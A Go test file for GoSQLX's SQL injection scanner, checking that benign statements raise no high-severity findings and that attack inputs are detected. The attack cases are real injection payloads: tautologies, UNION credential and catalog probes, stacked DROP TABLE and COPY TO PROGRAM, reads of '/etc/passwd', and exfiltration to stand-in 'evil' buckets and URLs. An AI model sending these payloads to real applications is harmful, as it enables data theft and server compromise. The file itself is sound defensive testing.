// Copyright 2026 GoSQLX Authors
// SPDX-License-Identifier: Apache-2.0

package security

import (
	"strings"
	"testing"

	"github.com/ajitpratap0/GoSQLX/pkg/gosqlx"
	"github.com/ajitpratap0/GoSQLX/pkg/sql/ast"
	"github.com/ajitpratap0/GoSQLX/pkg/sql/keywords"
)

// benignCases are ordinary production statements the scanner used to report as
// CRITICAL or HIGH (UAT group security-scanner). Neither ScanSQL nor Scan may
// report anything at HIGH or above for them.
var benignCases = []struct {
	name    string
	sql     string
	dialect keywords.SQLDialect
}{
	// Self-referencing assignments are not tautologies.
	{"update self reference", "UPDATE orders SET total = total + 1", keywords.DialectGeneric},
	{"update quantity param", "UPDATE inventory SET quantity = quantity - $1 WHERE product_id = $2 AND quantity >= $1", keywords.DialectPostgreSQL},
	{"update version", "UPDATE accounts SET balance_cents = balance_cents + $1, version = version + 1 WHERE id = $2 AND version = $3", keywords.DialectPostgreSQL},
	{"mysql duplicate key views", "INSERT INTO page_views (page_id, views) VALUES (?, 1) ON DUPLICATE KEY UPDATE views = views + 1", keywords.DialectMySQL},
	{"mysql duplicate key several", "INSERT INTO t (a) VALUES (1) ON DUPLICATE KEY UPDATE a = a + 1, b = VALUES(b) + 1", keywords.DialectMySQL},
	{"mysql login count", "UPDATE users SET last_login_at = NOW(), login_count = login_count + 1 WHERE id = ?", keywords.DialectMySQL},
	{"mariadb hits", "UPDATE counters SET hits = hits + 1, stock = stock - 1 WHERE id = 1", keywords.DialectMariaDB},
	{"sqlite upsert", "INSERT INTO kv (k, val) VALUES ('a', 1) ON CONFLICT (k) DO UPDATE SET val = val + excluded.val", keywords.DialectSQLite},
	{"sqlite stock", "UPDATE items SET stock = stock - 1 WHERE id = 3", keywords.DialectSQLite},
	{"oracle set column", "UPDATE t SET c = c + 1 WHERE id = 1", keywords.DialectOracle},
	{"clickhouse alter update", "ALTER TABLE sales UPDATE revenue = revenue * 1.1 WHERE d > '2024-01-01'", keywords.DialectClickHouse},
	{"snowflake qty", "UPDATE items SET qty = qty - 1 WHERE id = 1", keywords.DialectSnowflake},
	{"bigquery qty", "UPDATE ds.items SET qty = qty + 1 WHERE TRUE", keywords.DialectBigQuery},
	// Function-call equality is not column equality.
	{"object id", "SELECT 1 FROM sys.indexes WHERE name = 'IX' AND object_id = OBJECT_ID('dbo.Orders')", keywords.DialectSQLServer},
	// Catalog reads and ordinary UNIONs are not injection.
	{"information_schema read", "SELECT * FROM information_schema.columns WHERE table_schema = 'public' AND table_name = $1", keywords.DialectPostgreSQL},
	{"bigquery information_schema", "SELECT column_name FROM mydata.INFORMATION_SCHEMA.COLUMNS WHERE table_name = 'x'", keywords.DialectBigQuery},
	{"system tables", "SELECT database, name FROM system.tables WHERE engine = 'MergeTree'", keywords.DialectClickHouse},
	{"sqlite_master read", "SELECT name FROM sqlite_master WHERE type = 'table'", keywords.DialectSQLite},
	{"union all", "SELECT * FROM users WHERE id = $1 UNION ALL SELECT * FROM archived_users WHERE id = $1", keywords.DialectPostgreSQL},
	{"union", "SELECT a FROM t UNION SELECT b FROM u", keywords.DialectGeneric},
	{"recursive cte", "WITH RECURSIVE t(n) AS (VALUES (1) UNION ALL SELECT n + 1 FROM t WHERE n < 100) SELECT sum(n) FROM t", keywords.DialectPostgreSQL},
	{"sqlite recursive cte", "WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM c WHERE x < 10) SELECT x FROM c", keywords.DialectSQLite},
	{"mysql recursive cte", "WITH RECURSIVE seq AS (SELECT 1 AS n UNION ALL SELECT n + 1 FROM seq WHERE n < 5) SELECT * FROM seq", keywords.DialectMySQL},
	// Builder idioms.
	{"where 1=1 and", "SELECT id FROM users WHERE 1=1 AND status = $1", keywords.DialectPostgreSQL},
	{"prisma and 1=1", "DELETE FROM \"Post\" WHERE (\"Post\".\"id\" IN ($1,$2) AND 1=1)", keywords.DialectPostgreSQL},
	{"left join on 1=1", "SELECT * FROM a LEFT JOIN b ON 1=1", keywords.DialectPostgreSQL},
	// Comments after a complete statement.
	{"trailing comment", "SELECT 1; -- trailing", keywords.DialectGeneric},
	{"snowflake trailing comment", "SELECT 1; -- done", keywords.DialectSnowflake},
	{"line comment", "SELECT 1 -- note", keywords.DialectGeneric},
	{"block comment", "SELECT 1 /* note */", keywords.DialectGeneric},
	// Semicolons and comment markers inside strings and bodies.
	{"semicolon in string", "SELECT 'a; DROP TABLE t' AS x", keywords.DialectGeneric},
	{"dash in string", "SELECT '-- not a comment' AS x", keywords.DialectGeneric},
	{"sqlite trigger body", "CREATE TRIGGER tr AFTER INSERT ON t BEGIN UPDATE a SET n = n + 1; INSERT INTO log VALUES (1); END", keywords.DialectSQLite},
	{"mysql procedure", "CREATE PROCEDURE p() BEGIN DECLARE i INT DEFAULT 0; SET i = i + 1; UPDATE t SET c = c + i; END", keywords.DialectMySQL},
	{"oracle block", "BEGIN UPDATE t SET c = c + 1; COMMIT; END;", keywords.DialectOracle},
	{"oracle declare block", "DECLARE v NUMBER; BEGIN v := 1; UPDATE t SET c = c + v; END;", keywords.DialectOracle},
	{"oracle procedure", "CREATE OR REPLACE PROCEDURE p IS v NUMBER; BEGIN UPDATE t SET c = c + 1; COMMIT; END p;", keywords.DialectOracle},
	{"snowflake scripting", "BEGIN LET x := 1; SELECT :x; END;", keywords.DialectSnowflake},
	{"tsql procedure", "CREATE PROCEDURE dbo.p AS BEGIN SET NOCOUNT ON; UPDATE x SET y = y + 1; END", keywords.DialectSQLServer},
	{"postgres do block", "DO $$ BEGIN UPDATE t SET c = c + 1; END $$", keywords.DialectPostgreSQL},
	// Table functions with a fixed location.
	{"clickhouse s3 literal", "SELECT * FROM s3('https://bucket.s3.amazonaws.com/data.csv', 'CSV')", keywords.DialectClickHouse},
	{"clickhouse remote literal", "SELECT count() FROM remote('host:9000', db.t)", keywords.DialectClickHouse},
	{"clickhouse url literal", "SELECT * FROM url('https://example.com/a.csv', CSV)", keywords.DialectClickHouse},
	// Functions that are ordinary when used normally.
	{"extractvalue xml", "SELECT EXTRACTVALUE(xml_col, '/a/b') FROM docs", keywords.DialectMySQL},
}

func TestBenignSQLHasNoHighFindings(t *testing.T) {
	s := NewScanner()
	for _, tc := range benignCases {
		t.Run(tc.name, func(t *testing.T) {
			if r := s.ScanSQL(tc.sql); r.HasHighOrAbove() {
				t.Errorf("ScanSQL(%q) reported %+v", tc.sql, r.Findings)
			}
			tree, err := gosqlx.ParseWithDialect(tc.sql, tc.dialect)
			if err != nil {
				return // text scan only
			}
			defer ast.ReleaseAST(tree)
			if r := s.Scan(tree); r.HasHighOrAbove() {
				t.Errorf("Scan(%q) reported %+v", tc.sql, r.Findings)
			}
		})
	}
}

// attackCases must be detected by ScanSQL with the stated pattern at or above
// the stated severity. astToo adds the same expectation for Scan.
var attackCases = []struct {
	name    string
	sql     string
	pattern PatternType
	atLeast Severity
	dialect keywords.SQLDialect
	astToo  bool
}{
	// Constant-true predicates, however they are spelled.
	{"or 1=1", "SELECT * FROM users WHERE id = 1 OR 1=1", PatternTautology, SeverityCritical, keywords.DialectGeneric, true},
	{"or 2>1", "SELECT * FROM users WHERE id = 1 OR 2>1", PatternTautology, SeverityCritical, keywords.DialectGeneric, true},
	{"or 2 > 1 bigquery", "SELECT * FROM t WHERE id = 1 OR 2 > 1", PatternTautology, SeverityCritical, keywords.DialectBigQuery, true},
	{"or true", "SELECT * FROM t WHERE id = 1 OR TRUE", PatternTautology, SeverityCritical, keywords.DialectBigQuery, true},
	{"or string like", "SELECT * FROM t WHERE id = 1 OR 'x' LIKE 'x'", PatternTautology, SeverityCritical, keywords.DialectGeneric, true},
	{"or string like percent", "SELECT * FROM t WHERE id = 1 OR 'a' LIKE '%'", PatternTautology, SeverityCritical, keywords.DialectMySQL, true},
	{"or between", "SELECT * FROM t WHERE id = 1 OR 1 BETWEEN 0 AND 2", PatternTautology, SeverityCritical, keywords.DialectGeneric, true},
	{"or in", "SELECT * FROM t WHERE id = 1 OR 1 IN (1)", PatternTautology, SeverityCritical, keywords.DialectSnowflake, true},
	{"or string equals", "SELECT * FROM t WHERE id = '1' OR '1'='1'", PatternTautology, SeverityCritical, keywords.DialectGeneric, true},
	{"or col equals col", "SELECT * FROM t WHERE id = 1 OR a = a", PatternTautology, SeverityCritical, keywords.DialectGeneric, true},
	{"or 1 only mysql", "SELECT * FROM t WHERE id = 1 OR 1", PatternTautology, SeverityCritical, keywords.DialectMySQL, false},
	{"parenthesized", "SELECT * FROM t WHERE (id = 1 OR (1=1))", PatternTautology, SeverityCritical, keywords.DialectGeneric, true},
	{"fragment quote", "' OR '1'='1", PatternTautology, SeverityCritical, keywords.DialectGeneric, false},
	{"fragment comment", "admin' OR 1=1 --", PatternTautology, SeverityCritical, keywords.DialectGeneric, false},
	{"whole predicate", "DELETE FROM t WHERE 1=1", PatternTautology, SeverityMedium, keywords.DialectGeneric, true},
	// UNION with an injection fingerprint.
	{"union null padding", "SELECT a, b FROM t WHERE id = 1 UNION SELECT NULL, NULL", PatternUnionInjection, SeverityCritical, keywords.DialectGeneric, true},
	{"union information_schema", "SELECT a FROM t WHERE id = 1 UNION SELECT table_name FROM information_schema.tables", PatternUnionInjection, SeverityCritical, keywords.DialectGeneric, true},
	{"union sqlite_master", "SELECT a FROM t WHERE id = 1 UNION SELECT name FROM sqlite_master", PatternUnionInjection, SeverityCritical, keywords.DialectSQLite, true},
	{"union system tables", "SELECT a FROM t WHERE id = 1 UNION ALL SELECT name FROM system.tables", PatternUnionInjection, SeverityCritical, keywords.DialectClickHouse, true},
	{"union pg_catalog", "SELECT a FROM t WHERE id = 1 UNION SELECT usename FROM pg_catalog.pg_user", PatternUnionInjection, SeverityCritical, keywords.DialectPostgreSQL, true},
	{"union version", "SELECT a FROM t WHERE id = 1 UNION SELECT @@version", PatternUnionInjection, SeverityCritical, keywords.DialectMySQL, true},
	{"union credentials", "SELECT * FROM users WHERE id = 1 UNION SELECT username, password FROM users", PatternUnionGeneric, SeverityHigh, keywords.DialectGeneric, true},
	{"union column probe", "SELECT a, b, c FROM t WHERE id = 1 UNION SELECT 1, 2, 3", PatternUnionGeneric, SeverityHigh, keywords.DialectGeneric, true},
	{"union fragment", "' UNION SELECT a, b FROM x --", PatternUnionGeneric, SeverityHigh, keywords.DialectGeneric, false},
	// Stacked statements of any kind.
	{"stacked drop", "SELECT * FROM users WHERE id = 1; DROP TABLE users", PatternStackedQuery, SeverityCritical, keywords.DialectGeneric, true},
	{"stacked create role", "x'; CREATE ROLE evil SUPERUSER --", PatternStackedQuery, SeverityCritical, keywords.DialectPostgreSQL, false},
	{"stacked copy program", "SELECT 1; COPY (SELECT 1) TO PROGRAM 'id'", PatternStackedQuery, SeverityCritical, keywords.DialectPostgreSQL, false},
	{"stacked system", "SELECT 1; SYSTEM DROP DNS CACHE", PatternStackedQuery, SeverityCritical, keywords.DialectClickHouse, true},
	{"stacked unload", "SELECT 1; UNLOAD ('select 1') TO 's3://evil/x' IAM_ROLE 'r'", PatternStackedQuery, SeverityCritical, keywords.DialectGeneric, false},
	{"stacked copy from s3", "SELECT 1; COPY t FROM 's3://evil/x' IAM_ROLE 'r'", PatternStackedQuery, SeverityCritical, keywords.DialectGeneric, true},
	{"stacked export data", "SELECT 1; EXPORT DATA OPTIONS(uri='gs://evil/x*') AS SELECT 1", PatternStackedQuery, SeverityCritical, keywords.DialectBigQuery, false},
	{"stacked attach", "SELECT 1; ATTACH DATABASE '/tmp/x.db' AS x", PatternStackedQuery, SeverityCritical, keywords.DialectSQLite, true},
	{"stacked pragma", "SELECT 1; PRAGMA writable_schema = 1", PatternStackedQuery, SeverityCritical, keywords.DialectSQLite, true},
	{"stacked snowflake copy", "x'; COPY INTO @evil FROM (SELECT 1) --", PatternStackedQuery, SeverityCritical, keywords.DialectSnowflake, false},
	{"stacked system function", "SELECT 1; SELECT SYSTEM$GET_PRIVATELINK_CONFIG()", PatternStackedQuery, SeverityCritical, keywords.DialectSnowflake, false},
	{"stacked leading semicolon", "; DROP TABLE users", PatternStackedQuery, SeverityCritical, keywords.DialectGeneric, false},
	{"stacked after block", "BEGIN SELECT 1; END; DROP TABLE users", PatternStackedQuery, SeverityCritical, keywords.DialectGeneric, false},
	// Dangerous functions.
	{"pg_read_file", "SELECT pg_read_file('/etc/passwd')", PatternOutOfBand, SeverityCritical, keywords.DialectPostgreSQL, true},
	{"pg_ls_dir", "SELECT pg_ls_dir('.')", PatternOutOfBand, SeverityCritical, keywords.DialectPostgreSQL, true},
	{"lo_import", "SELECT lo_import('/etc/passwd')", PatternOutOfBand, SeverityCritical, keywords.DialectPostgreSQL, true},
	{"lo_export", "SELECT lo_export(1, '/tmp/x')", PatternOutOfBand, SeverityCritical, keywords.DialectPostgreSQL, true},
	{"load_extension", "SELECT load_extension('/tmp/evil.so')", PatternOutOfBand, SeverityCritical, keywords.DialectSQLite, true},
	{"extractvalue error based", "SELECT * FROM t WHERE id = 1 AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version())))", PatternDangerousFunc, SeverityHigh, keywords.DialectMySQL, true},
	{"updatexml error based", "SELECT * FROM t WHERE id = 1 AND UPDATEXML(1, CONCAT(0x7e, (SELECT user())), 1)", PatternDangerousFunc, SeverityHigh, keywords.DialectMySQL, true},
	{"blind ascii substring", "SELECT * FROM t WHERE id = 1 AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1), 1, 1)) > 64", PatternBooleanBased, SeverityHigh, keywords.DialectPostgreSQL, true},
	{"clickhouse url concat", "SELECT * FROM url(concat('http://evil/', x), CSV)", PatternOutOfBand, SeverityCritical, keywords.DialectClickHouse, true},
	{"clickhouse s3 param", "SELECT * FROM s3({u:String}, 'CSV')", PatternOutOfBand, SeverityCritical, keywords.DialectClickHouse, false},
	{"clickhouse remote column", "SELECT * FROM remote(h)", PatternOutOfBand, SeverityCritical, keywords.DialectClickHouse, true},
	// Comments that truncate a clause.
	{"comment after quote", "SELECT * FROM users WHERE name = 'admin' --'", PatternComment, SeverityHigh, keywords.DialectGeneric, false},
	{"comment closes injected quote", "admin'--", PatternComment, SeverityHigh, keywords.DialectGeneric, false},
	{"comment mid predicate", "SELECT * FROM users WHERE id = 1 AND -- hidden", PatternComment, SeverityHigh, keywords.DialectGeneric, false},
	{"comment swallows paren", "SELECT * FROM users WHERE (id = 1 -- )", PatternComment, SeverityHigh, keywords.DialectGeneric, false},
}

func severityRank(s Severity) int { return severityOrder[s] }

func hasFinding(r *ScanResult, p PatternType, atLeast Severity) bool {
	for _, f := range r.Findings {
		if f.Pattern == p && severityRank(f.Severity) >= severityRank(atLeast) {
			return true
		}
	}
	return false
}

func TestAttacksAreDetected(t *testing.T) {
	s := NewScanner()
	for _, tc := range attackCases {
		t.Run(tc.name, func(t *testing.T) {
			r := s.ScanSQL(tc.sql)
			if !hasFinding(r, tc.pattern, tc.atLeast) {
				t.Fatalf("ScanSQL(%q): no %s finding >= %s in %+v", tc.sql, tc.pattern, tc.atLeast, r.Findings)
			}
			for _, f := range r.Findings {
				if f.Line < 1 || f.Column < 1 {
					t.Errorf("ScanSQL(%q): finding without a position: %+v", tc.sql, f)
				}
			}
			if !tc.astToo {
				return
			}
			tree, err := gosqlx.ParseWithDialect(tc.sql, tc.dialect)
			if err != nil {
				t.Fatalf("parse %q: %v", tc.sql, err)
			}
			defer ast.ReleaseAST(tree)
			ar := s.Scan(tree)
			want := tc.pattern
			if want == PatternUnionInjection || want == PatternUnionGeneric {
				want = PatternUnionBased
			}
			wantSev := tc.atLeast
			if tc.name == "union null padding" {
				wantSev = SeverityHigh // Scan reports NULL padding as HIGH
			}
			if !hasFinding(ar, want, wantSev) {
				t.Fatalf("Scan(%q): no %s finding >= %s in %+v", tc.sql, want, wantSev, ar.Findings)
			}
			for _, f := range ar.Findings {
				if f.Line < 1 || f.Column < 1 {
					t.Errorf("Scan(%q): finding without a position: %+v", tc.sql, f)
				}
			}
		})
	}
}

// TestFindingPositions pins line and column for text findings.
func TestFindingPositions(t *testing.T) {
	sql := "SELECT *\nFROM users\nWHERE id = 1 OR 1=1"
	r := NewScanner().ScanSQL(sql)
	for _, f := range r.Findings {
		if f.Pattern == PatternTautology {
			if f.Line != 3 || f.Column != 17 {
				t.Errorf("tautology at %d:%d, want 3:17", f.Line, f.Column)
			}
			return
		}
	}
	t.Fatalf("no tautology finding: %+v", r.Findings)
}

// TestScanFindingsCarryPositions checks that AST findings point into the
// statement: the line of the offending clause, a positive column, and for a
// second statement the position of that statement.
func TestScanFindingsCarryPositions(t *testing.T) {
	s := NewScanner()
	for _, tc := range []struct {
		name, sql string
		pattern   PatternType
		line      int
	}{
		{"tautology on line 3", "SELECT *\nFROM users\nWHERE id = 1 OR 1=1", PatternTautology, 3},
		{"stacked on line 2", "SELECT 1;\nDROP TABLE users", PatternStackedQuery, 2},
		{"time based on line 2", "SELECT 1\nFROM t WHERE SLEEP(5) = 0", PatternTimeBased, 2},
	} {
		t.Run(tc.name, func(t *testing.T) {
			tree, err := gosqlx.Parse(tc.sql)
			if err != nil {
				t.Fatalf("parse: %v", err)
			}
			defer ast.ReleaseAST(tree)
			found := false
			for _, f := range s.Scan(tree).Findings {
				if f.Pattern != tc.pattern {
					continue
				}
				found = true
				if f.Line != tc.line || f.Column < 1 {
					t.Errorf("%s at %d:%d, want line %d and a column", f.Pattern, f.Line, f.Column, tc.line)
				}
			}
			if !found {
				t.Errorf("no %s finding", tc.pattern)
			}
		})
	}
}

// TestFindingPositionsSurviveBlanking pins that comments, dollar quotes and
// multi-byte text before a finding do not move its reported position.
func TestFindingPositionsSurviveBlanking(t *testing.T) {
	for _, tc := range []struct {
		name, sql string
		line, col int
	}{
		{"block comment before", "SELECT /* a comment */ * FROM t WHERE id = 1 OR 1=1", 1, 49},
		{"line comment before", "SELECT 1 -- note\nFROM t WHERE id = 1 OR 1=1", 2, 24},
		{"dollar quote before", "SELECT $$ some text $$, id FROM t WHERE id = 1 OR 1=1", 1, 51},
		{"multibyte before", "SELECT 'é', id FROM t WHERE id = 1 OR 1=1", 1, 39},
		{"executable comment", "SELECT 1 /*!50000 UNION SELECT NULL,NULL */", 1, 19},
	} {
		t.Run(tc.name, func(t *testing.T) {
			r := NewScanner().ScanSQL(tc.sql)
			if len(r.Findings) == 0 {
				t.Fatalf("no findings for %q", tc.sql)
			}
			for _, f := range r.Findings {
				if f.Pattern == PatternComment {
					continue
				}
				if f.Line != tc.line || f.Column != tc.col {
					t.Errorf("%s at %d:%d, want %d:%d", f.Pattern, f.Line, f.Column, tc.line, tc.col)
				}
			}
		})
	}
}

// TestStackedStatementsIgnoreBodies checks the statement splitter: a semicolon
// in a string, a comment, a block body or parentheses does not stack.
func TestStackedStatementsIgnoreBodies(t *testing.T) {
	s := NewScanner()
	for _, sql := range []string{
		"SELECT 'a;b'",
		"SELECT 1 -- ; DROP TABLE x",
		"SELECT 1 /* ; DROP TABLE x */",
		"SELECT \"a;b\"",
		"SELECT 1;",
		"SELECT 1;;",
		"CREATE TRIGGER t AFTER INSERT ON a BEGIN INSERT INTO b VALUES (1); DELETE FROM c; END",
		"SELECT CASE WHEN a THEN 1 ELSE 2 END",
		"BEGIN TRANSACTION",
	} {
		if r := s.ScanSQL(sql); hasFinding(r, PatternStackedQuery, SeverityMedium) {
			t.Errorf("ScanSQL(%q) reported stacked: %+v", sql, r.Findings)
		}
	}
}

// TestUnbalancedBlockDoesNotHideStatements checks the splitter's fallback: an
// opener without a matching END must not swallow the statements after it.
func TestUnbalancedBlockDoesNotHideStatements(t *testing.T) {
	r := NewScanner().ScanSQL("SELECT CASE WHEN 1=1 THEN 1; DROP TABLE users --")
	if !hasFinding(r, PatternStackedQuery, SeverityCritical) {
		t.Fatalf("DROP hidden by an unclosed CASE: %+v", r.Findings)
	}
}

func TestLiteralMatching(t *testing.T) {
	for _, tc := range []struct {
		s, p string
		want bool
	}{
		{"x", "x", true}, {"a", "%", true}, {"abc", "a%c", true}, {"abc", "a_c", true},
		{"abc", "a_", false}, {"", "%", true}, {"ab", "a", false}, {"é", "_", true},
	} {
		if got := likeConst(tc.s, tc.p); got != tc.want {
			t.Errorf("likeConst(%q, %q) = %v, want %v", tc.s, tc.p, got, tc.want)
		}
	}
	for _, tc := range []struct {
		a    constVal
		op   string
		b    constVal
		want bool
		ok   bool
	}{
		{constVal{kind: ckNum, num: 2}, ">", constVal{kind: ckNum, num: 1}, true, true},
		{constVal{kind: ckStr, str: "A"}, "=", constVal{kind: ckStr, str: "a"}, true, true},
		{constVal{kind: ckNum, num: 1}, "=", constVal{kind: ckStr, str: "1"}, true, true},
		{constVal{kind: ckNum, num: 1}, "=", constVal{kind: ckStr, str: "x"}, false, false},
		{constVal{kind: ckIdent, str: "a"}, "=", constVal{kind: ckIdent, str: "a"}, true, true},
		{constVal{kind: ckIdent, str: "a"}, "=", constVal{kind: ckIdent, str: "b"}, false, false},
		{constVal{kind: ckNull}, "=", constVal{kind: ckNull}, false, false},
	} {
		got, ok := cmpConst(tc.a, tc.op, tc.b)
		if got != tc.want || ok != tc.ok {
			t.Errorf("cmpConst(%+v %s %+v) = %v,%v want %v,%v", tc.a, tc.op, tc.b, got, ok, tc.want, tc.ok)
		}
	}
	if strings.ToLower("X") != "x" {
		t.Fatal("unreachable")
	}
}
